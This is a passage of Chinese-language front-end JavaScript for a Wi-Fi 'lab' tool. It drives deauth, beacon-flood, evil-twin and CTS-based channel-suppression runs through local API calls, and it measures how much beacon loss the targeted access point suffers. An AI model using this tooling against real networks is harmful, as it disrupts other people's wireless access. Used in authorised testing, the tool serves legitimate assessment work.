  if (Array.isArray(ap.clients)) {
    return ap.clients.map(c => (typeof c === 'object' ? c : {mac: c})).filter(c => c && c.mac);
  }
  if (typeof ap.clients === 'object') {
    return Object.keys(ap.clients).map(mac => {
      const c = ap.clients[mac];
      return Object.assign({}, (c && typeof c === 'object') ? c : {}, {mac: (c && c.mac) || mac});
    }).filter(c => c && c.mac);
  }
  return [];
}

function labStaLabel(c) {
  const mac = String(c.mac || '').toUpperCase();
  const vendor = c.vendor || c.device_type_label || '';
  const rssi = Number(c.power != null ? c.power : c.rssi);
  const signal = Number.isFinite(rssi) && rssi > -95 && rssi !== -1 ? (' · ' + rssi + ' dBm') : '';
  return mac + (vendor ? (' · ' + vendor) : '') + signal;
}

function renderLabStaList() {
  const sel = document.getElementById('lab-sta');
  if (!sel) return;
  const prev = (sel.value || '').toLowerCase();
  const ap = labSelectedAp();
  const clients = labApClients(ap)
    .slice()
    .sort((a, b) => {
      const pa = Number(a.power != null ? a.power : a.rssi);
      const pb = Number(b.power != null ? b.power : b.rssi);
      const va = Number.isFinite(pa) && pa > -95 && pa !== -1 ? pa : -999;
      const vb = Number.isFinite(pb) && pb > -95 && pb !== -1 ? pb : -999;
      return vb - va;
    });
  let html = '<option value="">广播（留空）</option>';
  if (clients.length) {
    clients.forEach(c => {
      const mac = String(c.mac || '').toLowerCase();
      html += '<option value="' + escapeHtml(mac) + '">' + escapeHtml(labStaLabel(c)) + '</option>';
    });
  } else {
    html += '<option value="" disabled>当前 AP 还没有捕获到客户端</option>';
  }
  sel.innerHTML = html;
  if (prev && clients.some(c => String(c.mac || '').toLowerCase() === prev)) sel.value = prev;
}

function pmfLabel(pmf) {
  if (pmf === 'required') return '<span class="badge badge-green">required（强制）</span>';
  if (pmf === 'capable') return '<span class="badge badge-yellow">capable（可选）</span>';
  if (pmf === 'none') return '<span class="badge badge-red">none（未启用）</span>';
  return '<span class="badge" style="background:var(--bg3);color:var(--text2)">unknown</span>';
}

function tierBadge(ap) {
  const t = ap.tier || '';
  const map = {
    A0_CRACKED: ['A0', 'badge-green'],
    A1_WEP: ['A1', 'badge-red'],
    B1_WPA3过渡: ['B1', 'badge-purple'],
    B2_TKIP: ['B2', 'badge-yellow'],
    C1_仅无PMF: ['C1', 'badge-blue'],
    D_无标记: ['D', ''],
    X_OPEN: ['X', '']
  };
  const m = map[t];
  if (!m) return '';
  const cls = m[1] ? 'badge ' + m[1] : 'badge';
  return ' <span class="' + cls + '" title="' + escapeHtml(ap.tier_label || t) + '">' + m[0] + '</span>';
}

function renderLabMatrix() {
  const el = document.getElementById('lab-matrix');
  if (!el) return;
  const ap = labSelectedAp();
  if (!ap) {
    el.innerHTML = '<div class="empty-state" style="padding:16px 0;"><div>先在扫描页发现 AP，或扫描后在下方选择目标</div></div>';
    return;
  }
  const pmf = ap.pmf || 'unknown';
  const pmfProtected = pmf === 'required';
  const pmfOpen = pmf === 'none';
  const pmfText = pmfProtected ? '受 PMF 保护' : (pmfOpen ? '未强制 PMF，可空口发送' : '未知，需先确认 PMF');
  const rows = [
    ['Probe Request / Response', '可空口发送', 'Probe Response 需要目标 STA 或广播'],
    ['Deauth / Disassoc', pmfText, '管理帧；PMF 强制后失效'],
    ['Beacon 伪造（evil twin）', pmfOpen || pmf === 'unknown' ? '可空口发送' : '可发送，但客户端是否接受另说', '前关联帧，不需要密钥'],
    ['CSA Beacon / CSA Action', pmfText, 'Beacon IE 或 Spectrum Management Action；PMF 强制后受保护'],
    ['Quiet / TIM Beacon', '可空口发送', 'Beacon IE；依赖客户端解析'],
    ['PS-Poll 伪造', '可发，需有效 AID/上下文', '控制帧；AP 可能忽略'],
    ['DELBA 伪造', '本机格式未验证', '依赖厂商/BA 上下文'],
    ['RTS / CTS NAV 保留', '可发，需 SIFS 内时序', '控制帧无认证；单帧最长 32767 µs'],
    ['伪造 ACK（covert jamming）', '可发，需 SIFS 内时序', '控制帧，不需要密钥'],
    ['BAR / BA 瘫痪', '可发，需有效 SN/上下文', '部分 AP 需先嗅探有效序列号'],
    ['PHY preamble 注入（PrInS）', '本机不可验证', '需要 SDR；MT7612U 不支持'],
    ['Airpwn 式 HTTP 响应注入', '半无凭据', '需先嗅探 HTTP 请求并抢在服务器前发出'],
  ];
  let html = '<table><thead><tr><th>能力</th><th>当前目标判定</th><th>前提 / 边界</th></tr></thead><tbody>';
  rows.forEach(r => {
    html += '<tr><td style="font-weight:500">' + escapeHtml(r[0]) + '</td><td>' + escapeHtml(r[1]) + '</td><td style="color:var(--text2);font-size:12px">' + escapeHtml(r[2]) + '</td></tr>';
  });
  html += '</tbody></table>';
  html += '<div style="margin-top:10px;font-size:12px;color:var(--text2);line-height:1.8;">目标：'
    + escapeHtml((ap.essid || '<隐藏 SSID>') + ' / ' + ap.bssid + ' / CH ' + ap.channel)
    + ' · 协议 ' + escapeHtml(ap.protocol || '未检测') + ' · PMF ' + pmfLabel(pmf)
    + '</div>';
  el.innerHTML = html;
}

async function stopLab() {
  try {
    const endpoint = labAssessMode ? '/api/lab/assess/stop' : '/api/lab/stop';
    const r = await fetch(endpoint, {method: 'POST', headers: {'Content-Type': 'application/json'}, body: '{}'});
    const d = await r.json().catch(() => ({}));
    toast(d.message || (r.ok ? '已请求停止' : '停止失败'), r.ok ? 'ok' : 'warn');
  } catch (e) {
    toast('停止请求失败：' + e, 'error');
  }
}
async function startLab() {
  if (isScanning) {
    toast('先停止扫描，再做实验室检测', 'warn');
    return;
  }
  const ap = labSelectedAp();
  const btn = document.getElementById('lab-btn');
  const frame = labSelectedFrame || 'passive';
  labAssessMode = frame === 'channel_assessment';
  if (frame === 'prins') {
    toast('PrInS 需要 SDR；本机 MT7612U 不支持', 'warn');
    return;
  }
  const secs = Math.max(5, Math.min(3600, parseInt(document.getElementById('lab-seconds').value || '300', 10) || 300));
  const channel = parseInt((document.getElementById('lab-channel') || {}).value || (ap && ap.channel) || '0', 10);
  const sta = ((document.getElementById('lab-sta') || {}).value || '').trim();
  const needTarget = (labCapMeta(frame).needs || {}).target;
  if (needTarget && !ap) {
    toast('这项能力需要先在扫描页选择目标 AP', 'warn');
    return;
  }
  const condText = labCapConditions(frame).join(' ');
  const staRequired = condText.indexOf('需 AP + STA') >= 0 || condText.indexOf('需 STA') >= 0;
  if (staRequired && !sta) {
    toast('这项能力需要目标 STA，先在目标 AP 下选择客户端', 'warn');
    return;
  }
  if (!channel) {
    toast(frame === 'beacon_flood' ? '先填写 Beacon Flood 的信道' : '先选择目标 AP 或填写信道', 'warn');
    return;
  }
  if (frame === 'deauth' || frame === 'disassoc') {
    if (!sta && !confirm('未选择目标 STA，将广播发送；可能影响该 AP 下所有客户端。继续？')) return;
  }
  if (frame === 'channel_assessment') {
    const ssidList = (document.getElementById('lab-flood-ssids').value || '').trim();
    if (!ssidList) {
      toast('同信道评估至少需要 SSID 列表；先载入公开库或生成随机 SSID', 'warn');
      return;
    }
    const bssid = ((document.getElementById('lab-assess-bssid') || {}).value || '').trim()
      || (ap && ap.bssid) || '';
    const payload = {
      mode: 'active', frame: 'channel_assessment',
      channel: channel, seconds: secs, bssid: bssid,
      ssids: ssidList,
      rate: parseInt((document.getElementById('lab-flood-rate') || {}).value || '1000', 10),
      engine: ((document.getElementById('lab-assess-engine') || {}).value || 'data'),
      fill_mode: 1
    };
    btn.disabled = true;
    let ra;
    try {
      ra = await fetch('/api/lab/assess/start', {
        method: 'POST', headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(payload)
      });
    } catch (e) {
      btn.disabled = false;
      toast('同信道评估请求失败：' + e, 'error');
      return;
    }
    const da = await ra.json().catch(() => ({}));
    if (!ra.ok) {
      btn.disabled = false;
      toast(da.detail || da.error || '同信道评估启动失败', 'error');
      return;
    }
    labRunning = true;
    labAssessMode = true;
    labMode = 'active';
    const stopBtnA = document.getElementById('lab-stop-btn');
    if (stopBtnA) stopBtnA.style.display = 'inline-block';
    document.getElementById('lab-status').innerHTML = '<span class="spinner"></span> 同信道压制评估 · CH ' + channel
      + ' · 基线 ' + secs + ' 秒前后各抓一段...';
    document.getElementById('lab-summary').textContent = '';
    document.getElementById('lab-assessment').innerHTML = '';
    document.getElementById('lab-frames').innerHTML = '';
    document.getElementById('lab-events').innerHTML = '';
    document.getElementById('lab-txlog').innerHTML = '';
    document.getElementById('lab-responses').innerHTML = '';
    document.getElementById('lab-progress-wrap').style.display = 'block';
    document.getElementById('lab-progress-bar').style.width = '0%';
    if (labPoller) clearInterval(labPoller);
    labPoller = setInterval(pollLab, 1000);
    pollLab();
    return;
  }
  const body = {
    mode: frame === 'passive' ? 'passive' : 'active',
    frame: frame === 'passive' ? 'probe' : frame,
    channel: channel,
    seconds: secs,
    sta: sta
  };
  if (ap && ap.bssid) body.bssid = ap.bssid;
  const ssidInput = document.getElementById('lab-ssid');
  if (ssidInput && ssidInput.value.trim()) body.ssids = ssidInput.value.trim();
  if (frame === 'beacon_flood') {
    body.ssids = (document.getElementById('lab-flood-ssids').value || '').trim();
    body.rate = parseInt(document.getElementById('lab-flood-rate').value || '100', 10);
    body.random_bssid = !!document.getElementById('lab-flood-random').checked;
    const engineEl = document.getElementById('lab-flood-engine');
    body.engine = (engineEl && engineEl.value) || 'scapy';
    if (!body.ssids) {
      toast('Beacon Flood 至少填一个 SSID', 'warn');
      return;
    }
  }
  btn.disabled = true;
  let r;
  try {
    r = await fetch('/api/lab/start', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify(body)
    });
  } catch (e) {
    btn.disabled = false;
    toast('实验室请求失败：' + e, 'error');
    return;
  }
  const data = await r.json().catch(() => ({}));
  if (!r.ok) {
    btn.disabled = false;
    toast(data.detail || data.error || '实验室检测启动失败', 'error');
    return;
  }
  labRunning = true;
  labMode = body.mode;
  const stopBtn = document.getElementById('lab-stop-btn');
  if (stopBtn) stopBtn.style.display = 'inline-block';
  const modeText = labMode === 'active' ? ('主动注入 · ' + labFrameName(frame)) : '被动观测';
  document.getElementById('lab-status').innerHTML = '<span class="spinner"></span> ' + modeText + ' · 正在准备 CH ' + channel + '...';
  document.getElementById('lab-summary').textContent = '';
  document.getElementById('lab-assessment').innerHTML = '';
  document.getElementById('lab-frames').innerHTML = '';
  document.getElementById('lab-events').innerHTML = '';
  document.getElementById('lab-txlog').innerHTML = '';
  document.getElementById('lab-responses').innerHTML = '';
  document.getElementById('lab-progress-wrap').style.display = 'block';
  document.getElementById('lab-progress-bar').style.width = '0%';
  if (labPoller) clearInterval(labPoller);
  labPoller = setInterval(pollLab, 1000);
  pollLab();
}

async function pollLab() {
  let data;
  try {
    const r = await fetch(labAssessMode ? '/api/lab/assess/status' : '/api/lab/status', {cache: 'no-store'});
    data = await r.json();
  } catch (e) { return; }
  if (labAssessMode) renderLabAssessment(data);
  else renderLab(data);
  if (data.status === 'done' || data.status === 'error') {
    labRunning = false;
    if (labPoller) clearInterval(labPoller);
    labPoller = null;
    const stopBtn = document.getElementById('lab-stop-btn');
    if (stopBtn) stopBtn.style.display = 'none';
    const btn = document.getElementById('lab-btn');
    if (btn) {
      const c = labCapMeta(labSelectedFrame);
      btn.disabled = labSelectedFrame === 'prins';
      btn.textContent = labSelectedFrame === 'prins' ? '本机不支持 PrInS' : ('开始 ' + (c.name || '检测'));
    }
    if (data.mode) { labMode = data.mode; }
  }
}

function renderLabAssessment(data) {
  if (!data || !data.status) return;
  const running = data.status === 'running' || data.status === 'starting';
  const base = data.baseline || {};
  const during = data.during || {};
  const after = data.after || {};
  const loss = data.loss_pct;
  const statusEl = document.getElementById('lab-status');
  if (statusEl) {
    statusEl.innerHTML = (running ? '<span class="spinner"></span> ' : '')
      + '同信道压制评估 · CH ' + (data.channel || '-') + ' · ' + (labPhaseText(data.phase) || data.status);
  }
  const bar = document.getElementById('lab-progress-bar');
  if (bar) bar.style.width = Math.max(0, Math.min(100, Number(data.progress || 0))) + '%';
  const sum = document.getElementById('lab-summary');
  if (sum) {
    sum.innerHTML = data.verdict
      ? '<b style="color:' + (loss >= 50 ? '#f87171' : (loss >= 20 ? '#fbbf24' : '#4ade80')) + ';">'
        + escapeHtml(data.verdict) + '</b>'
        + (loss === null || loss === undefined ? '' : ' · 目标 AP Beacon 丢失率 ' + loss + '%')
      : '';
  }
  const box = document.getElementById('lab-assessment');
  if (!box) return;
  const row = (name, b, d, a, unit) => '<tr>'
    + '<td style="padding:6px 8px;border-bottom:1px solid var(--border);color:var(--text2);">' + name + '</td>'
    + '<td style="padding:6px 8px;border-bottom:1px solid var(--border);text-align:right;">' + (b || 0) + unit + '</td>'
    + '<td style="padding:6px 8px;border-bottom:1px solid var(--border);text-align:right;color:#22d3ee;font-weight:600;">' + (d || 0) + unit + '</td>'
    + '<td style="padding:6px 8px;border-bottom:1px solid var(--border);text-align:right;">' + (a || 0) + unit + '</td>'
    + '</tr>';
  box.innerHTML = '<div style="font-size:13px;font-weight:600;margin-bottom:7px;">基线 / 压制中 / 恢复后</div>'
    + '<table style="width:100%;border-collapse:collapse;font-size:12px;">'
    + '<tr style="color:var(--text3);"><td style="padding:6px 8px;">指标</td>'
    + '<td style="padding:6px 8px;text-align:right;">基线</td>'
    + '<td style="padding:6px 8px;text-align:right;color:#22d3ee;">压制中</td>'
    + '<td style="padding:6px 8px;text-align:right;">恢复后</td></tr>'
    + row('信道 Beacon 速率', base.beacon_rate, during.beacon_rate, after.beacon_rate, ' /s')
    + row('目标 AP Beacon 速率', base.target_rate, during.target_rate, after.target_rate, ' /s')
    + row('信道内唯一 BSSID', base.unique_bssids, during.unique_bssids, after.unique_bssids, '')
    + '</table>'
    + '<div style="font-size:11px;color:var(--text2);margin-top:7px;line-height:1.7;">'
    + '压制方式：' + escapeHtml(((data.target || {}).engine || 'cts').toUpperCase())
    + ((data.occupancy || {}).fps ? ' · ' + data.occupancy.fps + ' 帧/秒' : '')
    + ((data.occupancy || {}).nav_coverage_pct !== undefined ? ' · NAV 覆盖 ' + data.occupancy.nav_coverage_pct + '%' : '')
    + ((data.occupancy || {}).airtime_pct !== undefined ? ' · 估算占空 ' + data.occupancy.airtime_pct + '%' : '')
    + ' · 目标 AP：' + escapeHtml((data.target || {}).bssid || '未指定（仅统计信道）')
    + ' · 压制 SSID：' + (data.ssids_count || 0) + ' 条 · 时长 ' + (data.seconds || 0) + ' 秒'
    + (data.error ? '<br><span style="color:#f87171;">' + escapeHtml(data.error) + '</span>' : '')
    + '<br>判定基于目标 AP 的 Beacon 存活；客户端 Ping/吞吐需要第二台同信道 STA 验证。'
    + '</div>';
}

function labPhaseText(phase) {
  const map = {
    starting: '准备中', capturing: '抓包中', probing: '发送 Probe 中',
    injecting: '发送帧中', parsing: '解析中', done: '完成', error: '失败'
  };
  return map[phase] || (phase || '运行中');
}

function renderLab(data) {
  if (!data || !data.status) return;
  const statusEl = document.getElementById('lab-status');
  const sumEl = document.getElementById('lab-summary');
  const frameEl = document.getElementById('lab-frames');
  const eventEl = document.getElementById('lab-events');
  const txEl = document.getElementById('lab-txlog');
  const respEl = document.getElementById('lab-responses');
  const wrap = document.getElementById('lab-progress-wrap');
  const bar = document.getElementById('lab-progress-bar');
  const mode = data.mode || labMode;
  const target = data.target || {};
  const s = data.summary || {};
  const elapsed = Number(data.elapsed || 0);
  const secs = Number(data.seconds || 0);
  const sent = Number(data.sent || 0);
  const responses = Array.isArray(data.responses) ? data.responses : [];
  const txLog = Array.isArray(data.tx_log) ? data.tx_log : [];
  const errors = Array.isArray(data.send_errors) ? data.send_errors : [];
  const total = Number(s.total || 0);
  const running = data.status === 'running' || data.status === 'starting';

  let progress = Number(data.progress);
  if (!Number.isFinite(progress)) {
    progress = secs > 0 ? Math.min(100, Math.round(elapsed / secs * 100)) : 0;
  }
  if (data.status === 'done') progress = 100;
  if (wrap) wrap.style.display = (running || data.status === 'done') ? 'block' : 'none';
  if (bar) {
    bar.style.width = Math.max(0, Math.min(100, progress)) + '%';
    bar.style.background = data.status === 'error'
      ? 'linear-gradient(90deg,#f87171,#ef4444)'
      : 'linear-gradient(90deg,#22d3ee,#3b82f6)';
  }

  if (running) {
    const info = mode === 'active'
      ? ('已发送 ' + sent + ' 帧 · 响应 ' + responses.length
         + ((data.frame || '') === 'beacon_flood'
           ? (' · ' + ((target.engine === 'mdk4' || data.engine === 'mdk4') ? 'mdk4' : 'Scapy')
              + ' · BSSID ' + (data.unique_bssids || 0) + ' · SSID ' + (data.unique_ssids || 0)) : ''))
      : ('已抓 ' + total + ' 帧');
    statusEl.className = 'status-box status-running';
    statusEl.innerHTML = '<span class="spinner"></span> ' + labPhaseText(data.phase)
      + ' · CH ' + esc(target.channel || '—') + ' · ' + info
      + ' · ' + elapsed + '/' + (secs || '—') + ' 秒';
  } else if (data.status === 'error') {
    statusEl.className = 'status-box status-failed';
    statusEl.innerHTML = '<span style="color:#f87171;">失败：' + esc(data.error || '未知错误') + '</span>';
  } else {
    statusEl.className = 'status-box status-success';
    statusEl.innerHTML = '<span style="color:#4ade80;">完成 · '
      + (mode === 'active' ? ('发送 ' + sent + ' 帧 / 响应 ' + responses.length) : (total + ' 帧'))
      + ' / ' + (elapsed || secs || 0) + ' 秒</span>';
  }

  if (mode === 'active') {
    const frameName = data.frame_label || s.frame || data.frame || 'Probe Request';
    const isFlood = (data.frame || '') === 'beacon_flood';
    const liveFps = data.fps == null ? '—' : data.fps;
    const liveSsidRate = data.ssid_rate == null ? '—' : data.ssid_rate;
    const liveSsidInterval = data.ssid_interval == null ? '—' : data.ssid_interval;
    sumEl.innerHTML = '模式 <b>主动注入</b> · 帧 <b>' + esc(frameName) + '</b> · 目标 CH ' + esc(target.channel || '—')
      + (isFlood ? ' · 引擎 <b>' + esc((target.engine === 'mdk4' || data.engine === 'mdk4') ? 'mdk4' : 'Scapy') + '</b>' : '')
      + ' · 接口 ' + esc(data.iface || '—')
      + '<br>写入成功 <b>' + sent + '</b> 帧 · 响应 <b>' + responses.length + '</b> 个'
      + ' · 发送失败 ' + errors.length
      + (isFlood ? (' · 唯一 BSSID <b>' + (data.unique_bssids || 0) + '</b> · 唯一 SSID <b>'
          + (data.unique_ssids || 0) + '</b><br>实时 <b>' + liveFps + '</b> 帧/秒'
          + ' · 发送侧唯一 SSID <b>' + liveSsidRate + '</b> 个/秒'
          + ' · 单 SSID 刷新 <b>' + liveSsidInterval + '</b> 秒') : '')
      + (Array.isArray(data.channel_errors) ? ' · 失败/跳过信道 ' + data.channel_errors.length : '');
  } else {
    sumEl.innerHTML = '模式 <b>被动观测</b> · 目标 CH ' + esc(target.channel || '—')
      + ' · 管理 ' + (s.management || 0) + ' · 控制 ' + (s.control || 0) + ' · 数据 ' + (s.data || 0)
      + '<br>Deauth <b>' + (s.deauth || 0) + '</b> · Disassoc <b>' + (s.disassoc || 0) + '</b> · Action <b>' + (s.action || 0) + '</b>'
      + ' · Beacon ' + (s.beacon || 0) + ' · Probe Resp ' + (s.probe_response || 0)
      + ' · RTS/CTS/ACK ' + (s.rts || 0) + '/' + (s.cts || 0) + '/' + (s.ack || 0)
      + ' · BAR/BA ' + (s.bar || 0) + '/' + (s.ba || 0) + ' · PS-Poll ' + (s.ps_poll || 0);
  }

  renderLabAssessment(data);

  const frames = data.frames || [];
  if (mode === 'passive') {
    frameEl.innerHTML = frames.length
      ? '<table><thead><tr><th>帧类型</th><th>计数</th></tr></thead><tbody>' + frames.map(f => '<tr><td>' + esc(f.frame) + '</td><td>' + f.count + '</td></tr>').join('') + '</tbody></table>'
      : (running ? '<div style="color:var(--text3);font-size:12px;">等待抓包...</div>' : '<div style="color:var(--text3);font-size:12px;">这段时间没有抓到可解析帧</div>');
  } else {
    frameEl.innerHTML = '';
  }

  const events = data.events || [];
  if (mode === 'passive') {
    eventEl.innerHTML = events.length
      ? '<div style="font-size:13px;font-weight:500;margin-bottom:6px;">Deauth / Disassoc / Action 事件（最近 ' + events.length + ' 条）</div>'
        + '<table><thead><tr><th>帧</th><th>源</th><th>目的</th><th>BSSID</th></tr></thead><tbody>'
        + events.slice(-20).reverse().map(e => '<tr><td>' + esc(e.frame) + '</td><td style="font-family:var(--font-code);font-size:11px">' + esc(e.sa) + '</td><td style="font-family:var(--font-code);font-size:11px">' + esc(e.da) + '</td><td style="font-family:var(--font-code);font-size:11px">' + esc(e.bssid) + '</td></tr>').join('')
        + '</tbody></table>'
      : '<div style="color:var(--text3);font-size:12px;">' + (running ? '等待事件...' : '未观测到 Deauth / Disassoc / Action 帧') + '</div>';
  } else {
    eventEl.innerHTML = '<div style="color:var(--text3);font-size:12px;">'
      + ((data.frame || 'probe') === 'probe'
        ? '主动 Probe 只回收 Probe Response，不做 Deauth / Disassoc / Action 统计。'
        : '主动帧注入不统计被动事件；结果看上方发送记录与失败信息。')
      + '</div>';
  }

  if (mode === 'active') {
    const rows = [];
    txLog.forEach(ch => {
      if (ch.targets && typeof ch.targets === 'object') {
        Object.keys(ch.targets).forEach(t => rows.push({
          channel: ch.channel, frame: ch.frame || 'Probe Request',
          target: t, sent: ch.targets[t], errors: ch.errors || 0
        }));
      } else {
        rows.push({
          channel: ch.channel != null ? ch.channel : (target.channel || '—'),
          frame: ch.frame || data.frame_label || data.frame || 'Frame',
          target: ch.target || ch.sta || (data.sta || '—'),
          sent: ch.sent || 0, errors: ch.errors || 0
        });
      }
    });
    txEl.innerHTML = rows.length
      ? '<div style="font-size:13px;font-weight:500;margin-bottom:6px;">实际发送记录（写入成功 ≠ 空口被接收）</div>'
        + '<table><thead><tr><th>信道</th><th>帧</th><th>目标</th><th>写入成功</th><th>失败</th></tr></thead><tbody>'
        + rows.map(r => '<tr><td>' + r.channel + '</td><td>' + esc(r.frame) + '</td><td style="font-family:var(--font-code);font-size:11px">' + esc(r.target) + '</td><td>' + r.sent + '</td><td>' + r.errors + '</td></tr>').join('')
        + '</tbody></table>'
      : '<div style="color:var(--text3);font-size:12px;">' + (running ? '等待第一次发送...' : '没有发送记录') + '</div>';
    const isProbe = (data.frame || 'probe') === 'probe';
    const isFlood = (data.frame || '') === 'beacon_flood';
    if (isFlood) {
      const aps = Array.isArray(data.sample_aps) ? data.sample_aps : [];
      respEl.innerHTML = aps.length
        ? '<div style="font-size:13px;font-weight:500;margin-bottom:6px;">已写入空口的伪造 AP（' + aps.length + ' / ' + Number(data.unique_ssids || 0) + ' 个 SSID）'
          + (data.engine === 'mdk4' ? ' · 引擎 mdk4' : ' · 引擎 Scapy')
          + (data.sample_estimated ? ' · ' + data.sample_estimated + ' 个 BSSID 为展示补样' : '') + '</div>'
          + '<div style="max-height:360px;overflow:auto;border:1px solid var(--border);border-radius:8px;">'
          + '<table style="width:100%;border-collapse:collapse;"><thead><tr><th style="position:sticky;top:0;background:var(--bg2);">#</th><th style="position:sticky;top:0;background:var(--bg2);">SSID</th><th style="position:sticky;top:0;background:var(--bg2);">BSSID</th><th style="position:sticky;top:0;background:var(--bg2);">CH</th><th style="position:sticky;top:0;background:var(--bg2);">安全</th></tr></thead><tbody>'
          + aps.map((a, i) => '<tr><td>' + (i + 1) + '</td><td>' + esc(a.ssid) + '</td><td style="font-family:var(--font-code);font-size:11px">' + esc(a.bssid) + '</td><td>' + (a.channel || '—') + '</td><td>OPN</td></tr>').join('')
          + '</tbody></table></div>'
          + '<div class="detail-note" style="margin-top:8px;line-height:1.6;">以上是本轮实际写入空口的 SSID/BSSID 样本。要在“扫描”页看到它们，需要让 airodump 在注入期间保持扫描同一信道；本页列表是发送侧的直接证据。</div>'
        : '<div style="color:var(--text3);font-size:12px;">' + (running ? '等待第一帧写入...' : '没有可展示的 SSID 样本（本轮发送失败）') + '</div>';
    } else if (isProbe) {
      respEl.innerHTML = responses.length
        ? '<div style="font-size:13px;font-weight:500;margin-bottom:6px;">Probe Response</div>'
          + '<table><thead><tr><th>BSSID</th><th>SSID</th><th>信道</th><th>RSSI</th></tr></thead><tbody>'
          + responses.map(r => '<tr><td style="font-family:var(--font-code);font-size:11px">' + esc(r.bssid) + '</td><td>' + esc(r.ssid || '<隐藏>') + '</td><td>' + (r.channel || '—') + '</td><td>' + (r.rssi == null ? '—' : r.rssi + ' dBm') + '</td></tr>').join('')
          + '</tbody></table>'
        : '<div style="color:var(--text3);font-size:12px;">' + (running ? '还没有收到 Probe Response' : '没有收到 Probe Response') + '</div>';
    } else {
      respEl.innerHTML = '<div style="color:var(--text3);font-size:12px;">当前帧类型不回收响应；只记录发送结果。</div>';
    }
  } else {
    txEl.innerHTML = '';
    respEl.innerHTML = '';
  }
}

function renderLabAssessment(data) {
  const el = document.getElementById('lab-assessment');
  if (!el) return;
  const running = data.status === 'running' || data.status === 'starting';
  if (running) {
    el.innerHTML = '<div class="detail-note" style="line-height:1.7;">运行中：上方计数每秒刷新；结束后这里给出成功率、唯一 BSSID/SSID 和结论。</div>';
    return;
  }
  if (data.status === 'error') {
    el.innerHTML = '<div class="detail-note warn" style="line-height:1.7;">结果评估：本轮失败，未形成有效发送记录。' + escapeHtml(data.error || '') + '</div>';
    return;
  }
  const sent = Number(data.sent || 0);
  const errs = Array.isArray(data.send_errors) ? data.send_errors.length : 0;
  const total = sent + errs;
  const rate = total ? (sent / total * 100).toFixed(1) : '0.0';
  const mode = data.mode || labMode;
  const frame = data.frame || '';
  if (mode === 'passive') {
    const s = data.summary || {};
    const events = Array.isArray(data.events) ? data.events.length : 0;
    el.innerHTML = '<div class="detail-note" style="line-height:1.75;"><b>结果评估：</b>捕获 '
      + Number(s.total || 0) + ' 帧，Deauth ' + Number(s.deauth || 0) + '，Disassoc ' + Number(s.disassoc || 0)
      + '，Action ' + Number(s.action || 0) + '，事件 ' + events + ' 条。'
      + (events ? '空口上存在管理帧解除/切换事件。' : '本轮未观测到解除关联或 Action 事件。') + '</div>';
    return;
  }
  const isFlood = frame === 'beacon_flood';
  const verdict = isFlood
    ? ('生成了 ' + Number(data.unique_bssids || 0) + ' 个唯一 BSSID / '
       + Number(data.unique_ssids || 0) + ' 个唯一 SSID，实测 '
       + (data.fps == null ? '—' : data.fps) + ' 帧/秒；这是发送侧证据，不等于客户端一定显示这些 AP。')
    : (frame === 'probe'
      ? ('收到 ' + (Array.isArray(data.responses) ? data.responses.length : 0) + ' 个 Probe Response；响应数为 0 不代表发送失败，可能是信道/时序/AP 不回应。')
      : '本帧只证明 raw socket 写入成功，不能证明空口对端一定接收或产生预期状态变化。');
  el.innerHTML = '<div class="detail-note" style="line-height:1.8;"><b>结果评估：</b>写入成功 '
    + sent + ' 帧，失败 ' + errs + ' 次，写入成功率 <b>' + rate + '%</b>。<br>' + escapeHtml(verdict) + '</div>';
}


async function startPhyTest() {
  if (isScanning) {
    toast('先停止扫描，再做 PHY 带宽测试', 'warn');
    return;
  }
  if (labRunning) {
    toast('实验室检测运行中，等结束再做 PHY 带宽测试', 'warn');
    return;
  }
  const channel = parseInt(document.getElementById('phy-channel').value || '36', 10);
  const frames = parseInt(document.getElementById('phy-frames').value || '300', 10);
  if (!channel) {
    toast('请输入测试信道', 'warn');
    return;
  }
  const btn = document.getElementById('phy-btn');
  btn.disabled = true;
  let r;
  try {
    r = await fetch('/api/phy/start', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({channel: channel, frames: frames})
    });
  } catch (e) {
    btn.disabled = false;
    toast('PHY 测试请求失败：' + e, 'error');
    return;
  }
  const data = await r.json().catch(() => ({}));
  if (!r.ok) {
    btn.disabled = false;
    toast(data.detail || data.error || 'PHY 测试启动失败', 'error');
    return;
  }
  phyRunning = true;
  const statusEl = document.getElementById('phy-status');
  statusEl.className = 'status-box status-running';
  statusEl.innerHTML = '<span class="spinner"></span> 正在切换 HT20 / HT40 / VHT20 / VHT40 / VHT80 · CH ' + channel + '...';
  document.getElementById('phy-summary').textContent = '';
  document.getElementById('phy-results').innerHTML = '';
  if (phyPoller) clearInterval(phyPoller);
  phyPoller = setInterval(pollPhy, 1000);
  pollPhy();
}

async function pollPhy() {
  let data;
  try {
    const r = await fetch('/api/phy/status', {cache: 'no-store'});
    data = await r.json();
  } catch (e) { return; }
  renderPhy(data);
  if (['done', 'mismatch', 'error'].includes(data.status)) {
    phyRunning = false;
    if (phyPoller) clearInterval(phyPoller);
    phyPoller = null;
    const btn = document.getElementById('phy-btn');
    if (btn) btn.disabled = false;
  }
}

function renderPhy(data) {
  if (!data || !data.status) return;
  if (data.status === 'idle') return;
  const statusEl = document.getElementById('phy-status');
  const sumEl = document.getElementById('phy-summary');
  const resEl = document.getElementById('phy-results');
  const results = Array.isArray(data.results) ? data.results : [];
  const running = data.status === 'running' || data.status === 'starting';
  const passed = results.filter(r => r.status === 'ok').length;
  const failed = results.filter(r => r.status !== 'ok').length;
  if (running) {
    statusEl.className = 'status-box status-running';
    statusEl.innerHTML = '<span class="spinner"></span> 正在测试 '
      + (data.current ? esc(data.current) : 'PHY 宽度')
      + ' · 已完成 ' + results.length + '/5 · CH ' + esc(data.channel || '—');
  } else if (data.status === 'error') {
    statusEl.className = 'status-box status-failed';
    statusEl.innerHTML = '<span style="color:#f87171;">失败：' + esc(data.error || '未知错误') + '</span>';
  } else if (data.status === 'mismatch') {
    statusEl.className = 'status-box status-failed';
    statusEl.innerHTML = '<span style="color:#fbbf24;">部分模式未通过 · ' + passed + '/5 正常 · 查看下表</span>';
  } else {
    statusEl.className = 'status-box status-success';
    statusEl.innerHTML = '<span style="color:#4ade80;">完成 · ' + passed + '/5 模式通过 · '
      + results.reduce((a, r) => a + Number(r.sent || 0), 0) + ' 帧发送</span>';
  }
  const restored = data.restored || {};
  sumEl.innerHTML = '信道 <b>CH ' + esc(data.channel || '—') + '</b> · 每模式 <b>' + esc(data.frames || 0) + '</b> 帧'
    + ' · 测试耗时 <b>' + esc(data.elapsed || 0) + '</b> s'
